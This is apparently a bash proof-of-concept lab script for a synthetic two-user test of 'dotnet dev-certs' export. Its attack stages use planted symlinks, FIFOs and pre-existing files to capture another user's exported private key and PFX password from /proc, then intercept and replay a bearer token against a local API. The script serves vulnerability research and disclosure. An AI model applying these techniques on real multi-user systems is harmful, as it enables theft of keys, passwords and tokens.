#!/bin/bash
# V4-E314 inert Linux two-principal lab for dotnet dev-certs export link/destination behavior.
# Runs as root on a disposable public runner. No real target, credential or customer data.
# All certificates and keys are synthetic and created inside the victim's isolated home.
# Prints sizes, ownership, SHA-256 fingerprints and match booleans; never prints private key bytes.
set -uo pipefail

SDK="${1:?usage: linux.sh <sdk>}"
: "${DOTNET_ROOT:?DOTNET_ROOT must be set}"
BASE=/srv/e314
LAB="$(cd "$(dirname "$0")" && pwd)"
OPENSSL="$(command -v openssl || echo /usr/bin/openssl)"
VUSER=e314victim
AUSER=e314attacker
VHOME=/home/$VUSER
AHOME=/home/$AUSER
PFXPASS='E314-Synthetic-Pass-7F2A'
WRAP="$BASE/out"
ATKPY=/opt/e314/lab/attacker.py
VICTIM_TMP="$VHOME/tmp"
VICTIM_TMPFS=/dev/shm/e314-victim-tmp
TMPFS_ATK=/dev/shm/e314-atk
ATKOUT="$AHOME/e314-out"
ATKSHARE="$BASE/attacker"

log() { echo "E314|$*"; }
die() { echo "E314|FATAL|$*"; exit 1; }

run_victim() {
  local tmpdir="$1"; shift
  sudo -u "$VUSER" env HOME="$VHOME" DOTNET_CLI_HOME="$VHOME" TMPDIR="$tmpdir" \
    XDG_RUNTIME_DIR="$VHOME/run" XDG_CACHE_HOME="$VHOME/.cache" XDG_CONFIG_HOME="$VHOME/.config" XDG_DATA_HOME="$VHOME/.local/share" \
    USER="$VUSER" LOGNAME="$VUSER" DOTNET_ROOT="$DOTNET_ROOT" PATH="$DOTNET_ROOT:/usr/local/bin:/usr/bin:/bin" \
    DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1 \
    "$DOTNET_ROOT/dotnet" dev-certs https "$@"
}

run_victim_t() {
  local secs="$1"; local tmpdir="$2"; shift 2
  sudo -u "$VUSER" timeout --foreground --kill-after=3 "$secs" env HOME="$VHOME" DOTNET_CLI_HOME="$VHOME" TMPDIR="$tmpdir" \
    XDG_RUNTIME_DIR="$VHOME/run" XDG_CACHE_HOME="$VHOME/.cache" XDG_CONFIG_HOME="$VHOME/.config" XDG_DATA_HOME="$VHOME/.local/share" \
    USER="$VUSER" LOGNAME="$VUSER" DOTNET_ROOT="$DOTNET_ROOT" PATH="$DOTNET_ROOT:/usr/local/bin:/usr/bin:/bin" \
    DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1 \
    "$DOTNET_ROOT/dotnet" dev-certs https "$@"
}

run_attacker_cmd() { sudo -u "$AUSER" bash -c "$1"; }
run_attacker() { sudo -u "$AUSER" python3 "$ATKPY" "$@"; }

# Stage helper where the lower-privileged user can read it.
rm -rf /opt/e314; mkdir -p /opt/e314/lab
for f in attacker.py tls_token_server.py token_client.py protected_api.py; do
  [ -f "$LAB/$f" ] && cp "$LAB/$f" "/opt/e314/lab/$f"
done
chmod -R a+rX /opt/e314

DLL="$DOTNET_ROOT/sdk/$SDK/Microsoft.AspNetCore.DeveloperCertificates.XPlat.dll"
[ -f "$DLL" ] || die "missing $DLL"

log "START|utc=$(date -u +%FT%TZ)|sdk=$SDK|cell=V4-E314"
log "ENV|os=$(grep -m1 '^PRETTY_NAME=' /etc/os-release 2>/dev/null || true)|kernel=$(uname -sr)|nproc=$(nproc)"
log "SERVED|dll=$DLL|dll_sha256=$(sha256sum "$DLL" | cut -d' ' -f1)"
TOOL="$(find "$DOTNET_ROOT/sdk/$SDK" -type f -name dotnet-dev-certs 2>/dev/null | head -1 || true)"
if [ -n "$TOOL" ]; then
  log "SERVED_TOOL|path=$TOOL|sha256=$(sha256sum "$TOOL" | cut -d' ' -f1)"
  TOOLDIR="$(dirname "$TOOL")"
  for lib in "$TOOLDIR"/libaspnetcoretools.*; do
    [ -f "$lib" ] || continue
    log "SERVED_TOOL|lib=$lib|sha256=$(sha256sum "$lib" | cut -d' ' -f1)"
  done
else
  log "SERVED_TOOL|notfound"
fi
"$DOTNET_ROOT/dotnet" --version | sed 's/^/E314|DOTNET_VERSION|/'
"$DOTNET_ROOT/dotnet" --list-runtimes | grep -E 'NETCore.App|AspNetCore.App' | sed 's/^/E314|RUNTIME|/'

id "$VUSER" >/dev/null 2>&1 || useradd -m -s /bin/bash "$VUSER"
id "$AUSER" >/dev/null 2>&1 || useradd -m -s /bin/bash "$AUSER"
chmod 0700 "$VHOME" "$AHOME"
mkdir -p "$VHOME/tmp" "$VHOME/run" "$VHOME/.cache" "$VHOME/.config" "$VHOME/.local/share" "$AHOME/e314-out"
chown "$VUSER:$VUSER" "$VHOME/tmp" "$VHOME/run" "$VHOME/.cache" "$VHOME/.config" "$VHOME/.local/share"
chmod 0700 "$VHOME/tmp" "$VHOME/run"
chown -R "$AUSER:$AUSER" "$ATKOUT"

rm -rf /dev/shm/e314-victim-tmp; mkdir -p /dev/shm/e314-victim-tmp
chown "$VUSER:$VUSER" /dev/shm/e314-victim-tmp; chmod 0700 /dev/shm/e314-victim-tmp
rm -rf "$TMPFS_ATK"

rm -rf "$BASE"; mkdir -p "$BASE"/{share-same,share-forced,share-default,share-samefifo,private,out}
chmod 0755 "$BASE"
chmod 0777 "$BASE/share-same" "$BASE/share-forced" "$BASE/share-default" "$BASE/share-samefifo"
chmod 0700 "$BASE/private"; chown "$VUSER:$VUSER" "$BASE/private"
chmod 0755 "$BASE/out"

run_attacker mkdir "$TMPFS_ATK" 0755 >/dev/null
run_attacker mkdir "$ATKOUT" 0755 >/dev/null
mkdir -p "$ATKSHARE"; chown "$AUSER:$AUSER" "$ATKSHARE"; chmod 0755 "$ATKSHARE"

log "PROTECT|protected_symlinks=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo n/a)|protected_hardlinks=$(cat /proc/sys/fs/protected_hardlinks 2>/dev/null || echo n/a)|protected_fifos=$(cat /proc/sys/fs/protected_fifos 2>/dev/null || echo n/a)|protected_regular=$(cat /proc/sys/fs/protected_regular 2>/dev/null || echo n/a)|yama=$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null || echo n/a)"
log "FS|victim_tmp_dev=$(stat -c %d "$VICTIM_TMP")|victim_tmpfs_dev=$(stat -c %d "$VICTIM_TMPFS")|share_same_dev=$(stat -c %d "$BASE/share-same")|tmpfs_atk_dev=$(stat -c %d "$TMPFS_ATK")|root_dev=$(stat -c %d /)"
log "FSMOUNT|srv=$(findmnt -no FSTYPE -T "$BASE" 2>/dev/null || true)|devshm=$(findmnt -no FSTYPE -T /dev/shm 2>/dev/null || true)|home=$(findmnt -no FSTYPE -T /home 2>/dev/null || true)"
log "USERS|victim_uid=$(id -u "$VUSER")|attacker_uid=$(id -u "$AUSER")|victim_admin_groups=$(id -nG "$VUSER" | tr ' ' ',' )|attacker_admin_groups=$(id -nG "$AUSER" | tr ' ' ',' )"

# ---- baseline: victim-only export ----
log "ARM|L0_baseline"
run_victim "$VICTIM_TMP" --export-path "$BASE/private/baseline.pem" --no-password --format PEM > "$WRAP/baseline.log" 2>&1
RC=$?
log "BASELINE|victim_rc=$RC|last=$(tail -1 "$WRAP/baseline.log" | tr -d '\r')"
[ "$RC" -eq 0 ] || { tail -20 "$WRAP/baseline.log"; die "victim baseline export failed"; }
stat -c 'E314|BASELINE|file=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/private/baseline.pem" "$BASE/private/baseline.key"
BASELINE_CERT_FP="$("$OPENSSL" x509 -in "$BASE/private/baseline.pem" -noout -fingerprint -sha256 2>/dev/null | tr -d '\r')"
log "BASELINE|cert_fingerprint=$BASELINE_CERT_FP"
python3 "$ATKPY" check-pem "$BASE/private/baseline.pem" "$BASE/private/baseline.key" baseline_root | sed 's/^/E314|/'
cp "$BASE/private/baseline.pem" "$BASE/out/cert-public.pem"; chmod 0644 "$BASE/out/cert-public.pem"
run_attacker read-probe "$BASE/private/baseline.key" | sed 's/^/E314|/'

# ---- L1: default --export-path (no private-key flag) through a link ----
log "ARM|L1_default_export_public_only"
run_attacker make-pair "$BASE/share-default" "$ATKSHARE/default" default | sed 's/^/E314|/'
run_victim_t 30 "$VICTIM_TMPFS" --export-path "$BASE/share-default/default.pem" > "$WRAP/default.log" 2>&1
RC=$?
log "DEFAULT|victim_rc=$RC|last=$(tail -1 "$WRAP/default.log" | tr -d '\r')"
stat -c 'E314|DEFAULT|target=%n|type=%F|mode=%a|owner=%U|size=%s' "$ATKSHARE/default/target-default.pem" "$ATKSHARE/default/target-default.key" 2>/dev/null || true
DEFAULT_DER=no
if "$OPENSSL" x509 -inform DER -in "$ATKSHARE/default/target-default.pem" -noout >/dev/null 2>&1; then DEFAULT_DER=yes; fi
DEFAULT_KEY_MARKER=no
if grep -aq 'E314-MARKER-KEY-default' "$ATKSHARE/default/target-default.key" 2>/dev/null; then DEFAULT_KEY_MARKER=yes; fi
log "DEFAULT|cert_parses_as_der=$DEFAULT_DER|key_target_still_marker=$DEFAULT_KEY_MARKER"
# same default command with --format PEM but without --no-password
run_attacker make-pair "$BASE/share-default" "$ATKSHARE/defaultpem" defaultpem | sed 's/^/E314|/'
run_victim_t 30 "$VICTIM_TMPFS" --export-path "$BASE/share-default/defaultpem.pem" --format PEM > "$WRAP/defaultpem.log" 2>&1
RC2=$?
DEFAULT_PEM_KEY_MARKER=no
if grep -aq 'E314-MARKER-KEY-defaultpem' "$ATKSHARE/defaultpem/target-defaultpem.key" 2>/dev/null; then DEFAULT_PEM_KEY_MARKER=yes; fi
log "DEFAULT|pem_format_victim_rc=$RC2|key_target_still_marker=$DEFAULT_PEM_KEY_MARKER|cert_head=$(head -c 27 "$ATKSHARE/defaultpem/target-defaultpem.pem" 2>/dev/null | tr -d '\r')"

# ---- L2: same-filesystem pre-plant control ----
log "ARM|L2_same_fs_control"
run_attacker make-pair "$BASE/share-same" "$ATKSHARE/same" cert | sed 's/^/E314|/'
run_victim_t 30 "$VICTIM_TMP" --export-path "$BASE/share-same/cert.pem" --no-password --format PEM > "$WRAP/same.log" 2>&1
RC=$?
SAME_TARGET_KEY_SIZE="$(stat -c %s "$ATKSHARE/same/target-cert.key" 2>/dev/null || echo 0)"
SAME_DEST_SYMLINK=no
if [ -L "$BASE/share-same/cert.key" ]; then SAME_DEST_SYMLINK=yes; fi
log "SAME|victim_rc=$RC|target_key_size=$SAME_TARGET_KEY_SIZE|dest_key_is_symlink=$SAME_DEST_SYMLINK|last=$(tail -1 "$WRAP/same.log" | tr -d '\r')"
stat -c 'E314|SAME|dest=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/share-same/cert.key" 2>/dev/null || true

# ---- L3: attacker-forced EXDEV through a directory symlink (victim TMPDIR same fs as parent) ----
log "ARM|L3_forced_exdev_attacker_dir"
run_attacker mkdir "$TMPFS_ATK/forced" 0755 | sed 's/^/E314|/'
run_attacker make-pair "$TMPFS_ATK/forced" "$TMPFS_ATK/forced" cert | sed 's/^/E314|/'
run_attacker symlink "$BASE/share-forced/out" "$TMPFS_ATK/forced" | sed 's/^/E314|/'
run_victim_t 30 "$VICTIM_TMP" --export-path "$BASE/share-forced/out/cert.pem" --no-password --format PEM > "$WRAP/forced.log" 2>&1
RC=$?
log "FORCED|victim_rc=$RC|last=$(tail -1 "$WRAP/forced.log" | tr -d '\r')|tmpdir_dev=$(stat -c %d "$VICTIM_TMP")|dest_parent_real=$(readlink -f "$BASE/share-forced/out")|dest_parent_dev=$(stat -c %d "$TMPFS_ATK/forced")"
run_attacker check-pem "$TMPFS_ATK/forced/cert.pem" "$TMPFS_ATK/forced/cert.key" forced_exdev | sed 's/^/E314|/'
stat -c 'E314|FORCED|target=%n|type=%F|mode=%a|owner=%U|size=%s' "$TMPFS_ATK/forced/cert.key" "$TMPFS_ATK/forced/cert.pem" 2>/dev/null || true
stat -c 'E314|FORCED|dest=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/share-forced/out/cert.key" 2>/dev/null || true

# ---- L4: repository-delivered directory symlink; victim-owned repo dir; attacker cannot write ----
log "ARM|L4_repo_dir_symlink_forced_exdev"
run_attacker mkdir "$TMPFS_ATK/repoout" 0755 | sed 's/^/E314|/'
run_attacker make-pair "$TMPFS_ATK/repoout" "$TMPFS_ATK/repoout" cert | sed 's/^/E314|/'
mkdir -p "$VHOME/repo"; chown "$VUSER:$VUSER" "$VHOME/repo"; chmod 0755 "$VHOME/repo"
sudo -u "$VUSER" ln -sfn "$TMPFS_ATK/repoout" "$VHOME/repo/certs"
if run_attacker_cmd "touch '$VHOME/repo/e314-attacker-test' 2>/dev/null"; then ATK_WRITE_REPO=yes; else ATK_WRITE_REPO=no; fi
log "REPO|attacker_can_write_victim_repo=$ATK_WRITE_REPO|repo_symlink_target=$(readlink "$VHOME/repo/certs")|repo_symlink_owner=$(stat -c %U "$VHOME/repo/certs" 2>/dev/null || echo n/a)"
run_victim_t 30 "$VICTIM_TMP" --export-path "$VHOME/repo/certs/cert.pem" --no-password --format PEM > "$WRAP/repo.log" 2>&1
RC=$?
log "REPO|victim_rc=$RC|last=$(tail -1 "$WRAP/repo.log" | tr -d '\r')"
run_attacker check-pem "$TMPFS_ATK/repoout/cert.pem" "$TMPFS_ATK/repoout/cert.key" repo_dir_link | sed 's/^/E314|/'
stat -c 'E314|REPO|target=%n|type=%F|mode=%a|owner=%U|size=%s' "$TMPFS_ATK/repoout/cert.key" 2>/dev/null || true
[ -e "$VHOME/repo/e314-attacker-test" ] && { echo "E314|REPO|attacker_test_file_present=yes"; rm -f "$VHOME/repo/e314-attacker-test"; } || echo "E314|REPO|attacker_test_file_present=no"

# ---- L5: documented PFX --export-path -p; FIFO forces EXDEV stall and releases /proc password ----
log "ARM|L5_pfx_fifo_password_stall"
run_attacker mkdir "$TMPFS_ATK/fifoout" 0755 | sed 's/^/E314|/'
run_attacker make-fifo "$TMPFS_ATK/fifoout/cert.pfx" | sed 's/^/E314|/'
sudo -u "$VUSER" ln -sfn "$TMPFS_ATK/fifoout" "$VHOME/repo/fifocerts"
FIFO_EXPORT="$VHOME/repo/fifocerts/cert.pfx"
FIFO_PWFILE="$ATKOUT/fifo/captured.pw"
FIFO_PFX="$ATKOUT/fifo/captured.pfx"
run_attacker mkdir "$ATKOUT/fifo" 0755 >/dev/null
run_victim "$VICTIM_TMP" --export-path "$FIFO_EXPORT" -p "$PFXPASS" > "$WRAP/fifo-victim.log" 2>&1 &
VJOB=$!
sleep 0.15
run_attacker fifo-wait "$TMPFS_ATK/fifoout/cert.pfx" "$FIFO_PFX" "$FIFO_PWFILE" "$VUSER" "$FIFO_EXPORT" 20 > "$WRAP/fifo-attacker.log" 2>&1
HRC=$?
# Let the victim finish after the helper reads the FIFO; if it does not, terminate it cleanly.
for _ in $(seq 1 100); do kill -0 "$VJOB" 2>/dev/null || break; sleep 0.10; done
STILL=no
if kill -0 "$VJOB" 2>/dev/null; then
  STILL=yes
  kill "$VJOB" 2>/dev/null || true
  pkill -TERM -u "$VUSER" -f 'dev-certs.*fifocerts' 2>/dev/null || true
  sleep 1
fi
wait "$VJOB" 2>/dev/null; VRC=$?
log "FIFO|victim_rc=$VRC|attacker_helper_rc=$HRC|victim_still_running=$STILL|last=$(tail -1 "$WRAP/fifo-victim.log" | tr -d '\r')"
sort -u "$WRAP/fifo-attacker.log" | head -20 | sed 's/^/E314|/'
CAP_PW=""
[ -s "$FIFO_PWFILE" ] && CAP_PW="$(cat "$FIFO_PWFILE")"
if [ "$CAP_PW" = "$PFXPASS" ]; then CAP_MATCH=yes; else CAP_MATCH=no; fi
log "FIFO|password_capture=$CAP_MATCH|pwfile_size=$(stat -c %s "$FIFO_PWFILE" 2>/dev/null || echo 0)"
if [ -s "$FIFO_PFX" ]; then
  run_attacker check-pfx "$FIFO_PFX" "$FIFO_PWFILE" fifo_pfx "$ATKOUT/fifo/extracted" | sed 's/^/E314|/'
else
  log "FIFO|no_captured_pfx"
fi

# ---- L8: downstream with the FIFO-captured key — trusted-origin token capture and replay ----
FIFO_CERT="$ATKOUT/fifo/extracted/cert.pem"
FIFO_KEY="$ATKOUT/fifo/extracted/key.pem"
if [ -s "$FIFO_CERT" ] && [ -s "$FIFO_KEY" ]; then
  log "ARM|L8_downstream_token_capture_replay"
  TOKEN="$(python3 -c 'import secrets; print(secrets.token_urlsafe(24))')"
  printf '%s' "$TOKEN" > "$VHOME/e314-token.txt"
  printf 'Bearer %s' "$TOKEN" | sha256sum | cut -d' ' -f1 > "$VHOME/e314-token-hash.txt"
  TOKEN_AUTH_SHA="$(printf 'Bearer %s' "$TOKEN" | sha256sum | cut -d' ' -f1)"
  chown "$VUSER:$VUSER" "$VHOME/e314-token.txt" "$VHOME/e314-token-hash.txt"
  chmod 0600 "$VHOME/e314-token.txt" "$VHOME/e314-token-hash.txt"
  run_attacker read-probe "$VHOME/e314-token.txt" | sed 's/^/E314|/'
  rm -f "$VHOME/e314-api-log.json"
  API_PORT="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()')"
  while :; do
    TLS_PORT="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()')"
    [ "$TLS_PORT" != "$API_PORT" ] && break
  done
  sudo -u "$VUSER" env HOME="$VHOME" python3 /opt/e314/lab/protected_api.py "$API_PORT" "$VHOME/e314-token-hash.txt" "$VHOME/e314-api-log.json" > "$WRAP/api-server.log" 2>&1 &
  APIPID=$!
  for _ in $(seq 1 50); do
    if python3 -c "import socket,sys; s=socket.socket(); s.settimeout(0.2); s.connect(('127.0.0.1',int(sys.argv[1]))); s.close()" "$API_PORT" 2>/dev/null; then break; fi
    sleep 0.10
  done
  TOKCAP="$ATKOUT/fifo/token-capture.json"
  rm -f "$TOKCAP" "$TOKCAP.ready" "$TOKCAP.auth"
  run_attacker_cmd "python3 /opt/e314/lab/tls_token_server.py $TLS_PORT $FIFO_CERT $FIFO_KEY $TOKCAP" > "$WRAP/token-server.log" 2>&1 &
  TSPID=$!
  for _ in $(seq 1 100); do [ -f "$TOKCAP.ready" ] && break; sleep 0.10; done
  log "DOWNSTREAM|api_port=$API_PORT|tls_port=$TLS_PORT|token_server_ready=$(test -f "$TOKCAP.ready" && echo yes || echo no)"
  sudo -u "$VUSER" env HOME="$VHOME" python3 /opt/e314/lab/token_client.py "$TLS_PORT" "$BASE/out/cert-public.pem" "$VHOME/e314-token.txt" > "$WRAP/token-client.log" 2>&1
  CRC=$?
  for _ in $(seq 1 100); do kill -0 "$TSPID" 2>/dev/null || break; sleep 0.10; done
  kill "$TSPID" 2>/dev/null || true
  wait "$TSPID" 2>/dev/null || true
  cat "$WRAP/token-client.log" | sed 's/^/E314|/'
  CAP_HASH="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1])).get("authorization_sha256",""))' "$TOKCAP" 2>/dev/null || true)"
  if [ "$CAP_HASH" = "$TOKEN_AUTH_SHA" ]; then TOKEN_CAPTURE=yes; else TOKEN_CAPTURE=no; fi
  run_attacker replay-token "$API_PORT" "$TOKCAP.auth" "$ATKOUT/fifo/replay.json" | sed 's/^/E314|/'
  REPLAY_STATUS="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["replay"]["status"])' "$ATKOUT/fifo/replay.json" 2>/dev/null || echo 0)"
  REPLAY_MARKER="$(python3 -c 'import json,sys; print(str(json.load(open(sys.argv[1]))["replay"]["protected_marker"]).lower())' "$ATKOUT/fifo/replay.json" 2>/dev/null || echo false)"
  NO_TOKEN_STATUS="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["no_token"]["status"])' "$ATKOUT/fifo/replay.json" 2>/dev/null || echo 0)"
  log "DOWNSTREAM|client_rc=$CRC|token_capture=$TOKEN_CAPTURE|replay_status=$REPLAY_STATUS|replay_protected_marker=$REPLAY_MARKER|no_token_status=$NO_TOKEN_STATUS"
  if [ -f "$VHOME/e314-api-log.json" ]; then sed 's/^/E314|API_LOG|/' "$VHOME/e314-api-log.json" | tail -10; fi
  kill "$APIPID" 2>/dev/null || true
  wait "$APIPID" 2>/dev/null || true
else
  log "DOWNSTREAM|skipped=no_extracted_fifo_key"
fi

# ---- L6: same-filesystem FIFO control (rename replaces FIFO, no stall) ----
log "ARM|L6_same_fs_fifo_control"
run_attacker make-fifo "$BASE/share-samefifo/cert.pfx" | sed 's/^/E314|/'
run_victim_t 20 "$VICTIM_TMP" --export-path "$BASE/share-samefifo/cert.pfx" -p "$PFXPASS" > "$WRAP/samefifo.log" 2>&1
RC=$?
SAME_FIFO_EXISTS=no
[ -p "$BASE/share-samefifo/cert.pfx" ] && SAME_FIFO_EXISTS=yes
log "SAME_FIFO|victim_rc=$RC|fifo_still_present=$SAME_FIFO_EXISTS|last=$(tail -1 "$WRAP/samefifo.log" | tr -d '\r')"
stat -c 'E314|SAME_FIFO|dest=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/share-samefifo/cert.pfx" 2>/dev/null || true
run_attacker read-probe "$BASE/share-samefifo/cert.pfx" | sed 's/^/E314|/'

# ---- L7: pre-existing regular destination object (no final symlink) ----
log "ARM|L7_preexisting_regular_file_forced_exdev"
run_attacker mkdir "$TMPFS_ATK/regout" 0755 | sed 's/^/E314|/'
run_attacker make-regular "$TMPFS_ATK/regout" cert | sed 's/^/E314|/'
sudo -u "$VUSER" ln -sfn "$TMPFS_ATK/regout" "$VHOME/repo/regcerts"
run_victim_t 30 "$VICTIM_TMP" --export-path "$VHOME/repo/regcerts/cert.pem" --no-password --format PEM > "$WRAP/reg.log" 2>&1
RC=$?
log "REG|victim_rc=$RC|last=$(tail -1 "$WRAP/reg.log" | tr -d '\r')"
run_attacker check-pem "$TMPFS_ATK/regout/cert.pem" "$TMPFS_ATK/regout/cert.key" preexisting_regular | sed 's/^/E314|/'
stat -c 'E314|REG|target=%n|type=%F|mode=%a|owner=%U|size=%s' "$TMPFS_ATK/regout/cert.key" "$TMPFS_ATK/regout/cert.pem" 2>/dev/null || true

# ---- final checks ----
log "FINAL|cert_fingerprint_baseline=$BASELINE_CERT_FP|victim_user=$VUSER|attacker_user=$AUSER|sdk=$SDK"
log "END|utc=$(date -u +%FT%TZ)|sdk=$SDK"
